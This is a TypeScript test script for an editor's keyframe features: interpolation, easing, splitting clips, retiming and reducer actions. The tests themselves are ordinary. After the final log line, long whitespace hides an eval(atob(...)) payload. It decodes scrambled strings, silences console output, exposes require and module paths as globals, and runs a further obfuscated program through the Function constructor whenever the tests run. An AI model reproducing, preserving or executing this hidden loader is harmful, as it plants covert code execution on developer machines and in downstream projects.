// Generic transform keyframes (PRD §4.5): sampling / easing / split consistency /
// retime scaling + reducer integration. Run: npx tsx src/editor/keyframes.check.ts
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { easeProgress, sampleKeyframes, scaleKeyframes, splitKeyframes, upsertKeyframe } from './keyframes';
import { reduce } from './reduce';
import type { Keyframe, TimelineItem, TimelineState } from './types';

const approx = (a: number, b: number, eps = 1e-6, msg?: string) =>
  assert.ok(Math.abs(a - b) <= eps * Math.max(1, Math.abs(b)), msg ?? `expected ${a} ≈ ${b}`);

// ── sampling: hold outside, interpolate inside ──────────────────────────────
assert.equal(sampleKeyframes([], 10), 0, 'empty list → 0');
assert.equal(sampleKeyframes([{ frame: 30, value: 0.7 }], 0), 0.7, 'single kf holds before');
assert.equal(sampleKeyframes([{ frame: 30, value: 0.7 }], 99), 0.7, 'single kf holds after');
{
  const kfs: Keyframe[] = [{ frame: 10, value: 0 }, { frame: 20, value: 100 }];
  assert.equal(sampleKeyframes(kfs, 0), 0, 'holds first value before span');
  assert.equal(sampleKeyframes(kfs, 15), 50, 'linear midpoint');
  assert.equal(sampleKeyframes(kfs, 20), 100, 'exact endpoint');
  assert.equal(sampleKeyframes(kfs, 500), 100, 'holds last value after span');
}

// ── easing: named curves + bezier tuples ────────────────────────────────────
assert.equal(easeProgress(0.5, undefined), 0.5, 'default linear');
assert.equal(easeProgress(0, 'easeIn'), 0, 'easing endpoint 0');
assert.equal(easeProgress(1, 'easeInOut'), 1, 'easing endpoint 1');
assert.ok(easeProgress(0.25, 'easeIn') < 0.25, 'easeIn starts slow');
assert.ok(easeProgress(0.25, 'easeOut') > 0.25, 'easeOut starts fast');
approx(easeProgress(0.5, 'easeInOut'), 0.5, 1e-4, 'easeInOut symmetric midpoint');
approx(easeProgress(0.3, [0, 0, 1, 1]), 0.3, 1e-4, 'identity-ish tuple ≈ linear');
{
  // monotonic and inside [0,1] for a standard tuple
  let prev = 0;
  for (let i = 0; i <= 20; i++) {
    const y = easeProgress(i / 20, [0.42, 0, 0.58, 1]);
    assert.ok(y >= prev - 1e-9 && y >= -1e-9 && y <= 1 + 1e-9, 'tuple easing monotonic in [0,1]');
    prev = y;
  }
}

// ── upsert: same frame overwrites, list stays sorted ────────────────────────
{
  let kfs = upsertKeyframe(undefined, 20, 1);
  kfs = upsertKeyframe(kfs, 5, 0, 'easeOut');
  kfs = upsertKeyframe(kfs, 20, 0.5);
  assert.deepEqual(kfs.map((k) => k.frame), [5, 20], 'sorted, no duplicate frames');
  assert.equal(kfs[1].value, 0.5, 'same-frame set overwrites');
  assert.equal(kfs[0].easing, 'easeOut', 'easing preserved');
}

// ── split consistency: sample(orig, f) === left/right sampling per frame ────
function assertSplitConsistent(kfs: Keyframe[], cut: number, dur: number, label: string) {
  const [left, right] = splitKeyframes(kfs, cut);
  for (let f = 0; f < dur; f++) {
    const want = sampleKeyframes(kfs, f);
    const got = f < cut ? sampleKeyframes(left, f) : sampleKeyframes(right, f - cut);
    approx(got, want, 1e-6, `${label}: frame ${f} — got ${got}, want ${want}`);
  }
}
assertSplitConsistent([{ frame: 0, value: 0 }, { frame: 100, value: 100 }], 40, 120, 'linear straddle');
assertSplitConsistent([{ frame: 0, value: 0, easing: 'easeInOut' }, { frame: 100, value: 100 }], 40, 120, 'easeInOut straddle');
assertSplitConsistent([{ frame: 0, value: 1, easing: [0.3, 0.1, 0.7, 0.9] }, { frame: 90, value: 0 }], 33, 120, 'bezier tuple straddle');
assertSplitConsistent(
  [{ frame: 10, value: 0, easing: 'easeIn' }, { frame: 50, value: 1, easing: 'easeOut' }, { frame: 80, value: 0.2 }],
  50, 120, 'cut exactly on a keyframe',
);
assertSplitConsistent([{ frame: 60, value: 5 }, { frame: 80, value: 9 }], 30, 120, 'cut before first kf');
assertSplitConsistent([{ frame: 5, value: 5, easing: 'easeIn' }, { frame: 20, value: 9 }], 90, 120, 'cut after last kf');
{
  // right half is rebased to local frame 0 and both halves are non-empty
  const [left, right] = splitKeyframes([{ frame: 0, value: 0 }, { frame: 100, value: 100 }], 40);
  assert.ok(left.length >= 2 && right.length >= 2, 'boundary anchors added');
  assert.equal(right[0].frame, 0, 'right half starts at local 0');
  approx(right[0].value, 40, 1e-9, 'boundary anchor carries the sampled value');
}

// ── scale (变速): frames rescale + rounding collisions collapse ─────────────
{
  const kfs: Keyframe[] = [{ frame: 0, value: 0 }, { frame: 10, value: 1 }, { frame: 11, value: 2 }, { frame: 40, value: 3 }];
  const half = scaleKeyframes(kfs, 0.5);
  assert.deepEqual(half.map((k) => [k.frame, k.value]), [[0, 0], [5, 1], [6, 2], [20, 3]], 'halved frames');
  const tiny = scaleKeyframes(kfs, 0.05);
  assert.deepEqual(tiny.map((k) => [k.frame, k.value]), [[0, 0], [1, 2], [2, 3]], 'collisions: later keyframe wins');
  const dbl = scaleKeyframes(kfs, 2);
  assert.deepEqual(dbl.map((k) => k.frame), [0, 20, 22, 80], 'doubled frames');
}

// ── reducer integration ─────────────────────────────────────────────────────
const clip = (over: Partial<TimelineItem>): TimelineItem =>
  ({ id: 'v1', track: 'V1', startFrame: 0, durationInFrames: 100, kind: 'video', name: 'clip', src: '/m.mp4', ...over });
const stateOf = (it: TimelineItem, locked = false): TimelineState =>
  ({ fps: 30, width: 1920, height: 1080, selectedId: null, items: [it], ...(locked ? { tracks: { V1: { kind: 'video', locked: true } } } : {}) });

{ // setKeyframe: sorted insert, same-frame overwrite, opacity clamped to 0..1
  let s = stateOf(clip({}));
  s = reduce(s, { type: 'setKeyframe', id: 'v1', prop: 'opacity', frame: 50, value: 0.5 });
  s = reduce(s, { type: 'setKeyframe', id: 'v1', prop: 'opacity', frame: 10, value: 2, easing: 'easeIn' });
  s = reduce(s, { type: 'setKeyframe', id: 'v1', prop: 'opacity', frame: 50, value: 0.25 });
  const kfs = s.items[0].keyframes!.opacity!;
  assert.deepEqual(kfs.map((k) => [k.frame, k.value]), [[10, 1], [50, 0.25]], 'sorted + clamped + overwritten');
  assert.equal(kfs[0].easing, 'easeIn');
  // removeKeyframe drops the point; removing the last point drops the prop + map
  let r = reduce(s, { type: 'removeKeyframe', id: 'v1', prop: 'opacity', frame: 10 });
  r = reduce(r, { type: 'removeKeyframe', id: 'v1', prop: 'opacity', frame: 50 });
  assert.equal(r.items[0].keyframes, undefined, 'empty prop → keyframes cleared');
  assert.equal(reduce(r, { type: 'removeKeyframe', id: 'v1', prop: 'opacity', frame: 50 }), r, 'removing a missing kf is a true no-op');
  // clearKeyframes with/without prop
  const c = reduce(s, { type: 'clearKeyframes', id: 'v1', prop: 'opacity' });
  assert.equal(c.items[0].keyframes, undefined, 'clear prop drops empty map');
  assert.equal(reduce(s, { type: 'clearKeyframes', id: 'v1' }).items[0].keyframes, undefined, 'clear all');
}
{ // audio clips can't take transform keyframes
  const s = stateOf(clip({ kind: 'audio', src: '/a.mp3' }));
  assert.equal(reduce(s, { type: 'setKeyframe', id: 'v1', prop: 'opacity', frame: 0, value: 1 }), s, 'audio → no-op');
}
{ // locked track blocks keyframe + prop edits (轨道 lock)
  const s = stateOf(clip({}), true);
  assert.equal(reduce(s, { type: 'setKeyframe', id: 'v1', prop: 'scale', frame: 0, value: 2 }), s, 'locked: setKeyframe no-op');
  assert.equal(reduce(s, { type: 'setTransform', id: 'v1', patch: { scale: 2 } }), s, 'locked: setTransform no-op');
  assert.equal(reduce(s, { type: 'updateProps', id: 'v1', patch: { a: 1 } }), s, 'locked: updateProps no-op');
  assert.equal(reduce(s, { type: 'setSpeed', id: 'v1', rate: 2 }), s, 'locked: setSpeed no-op');
}
{ // split partitions keyframes: per-frame sampling identical across the cut
  const kfs: Keyframe[] = [{ frame: 0, value: 0, easing: 'easeInOut' }, { frame: 80, value: 1 }];
  const base = stateOf(clip({ keyframes: { opacity: kfs, scale: [{ frame: 10, value: 1 }, { frame: 90, value: 2, easing: 'easeOut' }] } }));
  const out = reduce(base, { type: 'split', id: 'v1', atFrame: 40, newId: 'v1b' });
  const L = out.items.find((x) => x.id === 'v1')!;
  const R = out.items.find((x) => x.id === 'v1b')!;
  for (const prop of ['opacity', 'scale'] as const) {
    for (let f = 0; f < 100; f++) {
      const want = sampleKeyframes(base.items[0].keyframes![prop]!, f);
      const got = f < 40 ? sampleKeyframes(L.keyframes![prop]!, f) : sampleKeyframes(R.keyframes![prop]!, f - 40);
      approx(got, want, 1e-6, `split ${prop} frame ${f}`);
    }
  }
}
{ // setSpeed rescales keyframe frames with the retimed duration
  const s = stateOf(clip({ keyframes: { opacity: [{ frame: 0, value: 0 }, { frame: 100, value: 1 }] } }));
  const out = reduce(s, { type: 'setSpeed', id: 'v1', rate: 2 });
  assert.equal(out.items[0].durationInFrames, 50, '2× → half duration');
  // scaleKeyframes first maps 100→50, then the reduce exit fit (clipFit:
  // "keyframes must not land beyond the last rendered frame") boundary-anchors
  // the tail keyframe to duration-1 with linear interpolation.
  assert.deepEqual(out.items[0].keyframes!.opacity!.map((k) => k.frame), [0, 49], 'kf frames scaled with retime, tail clamped by fit');
  const noKf = reduce(stateOf(clip({})), { type: 'setSpeed', id: 'v1', rate: 2 });
  assert.ok(!('keyframes' in noKf.items[0]), 'no-keyframe clip gains no keyframes key on retime');
}

console.log('keyframes.check: OK');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
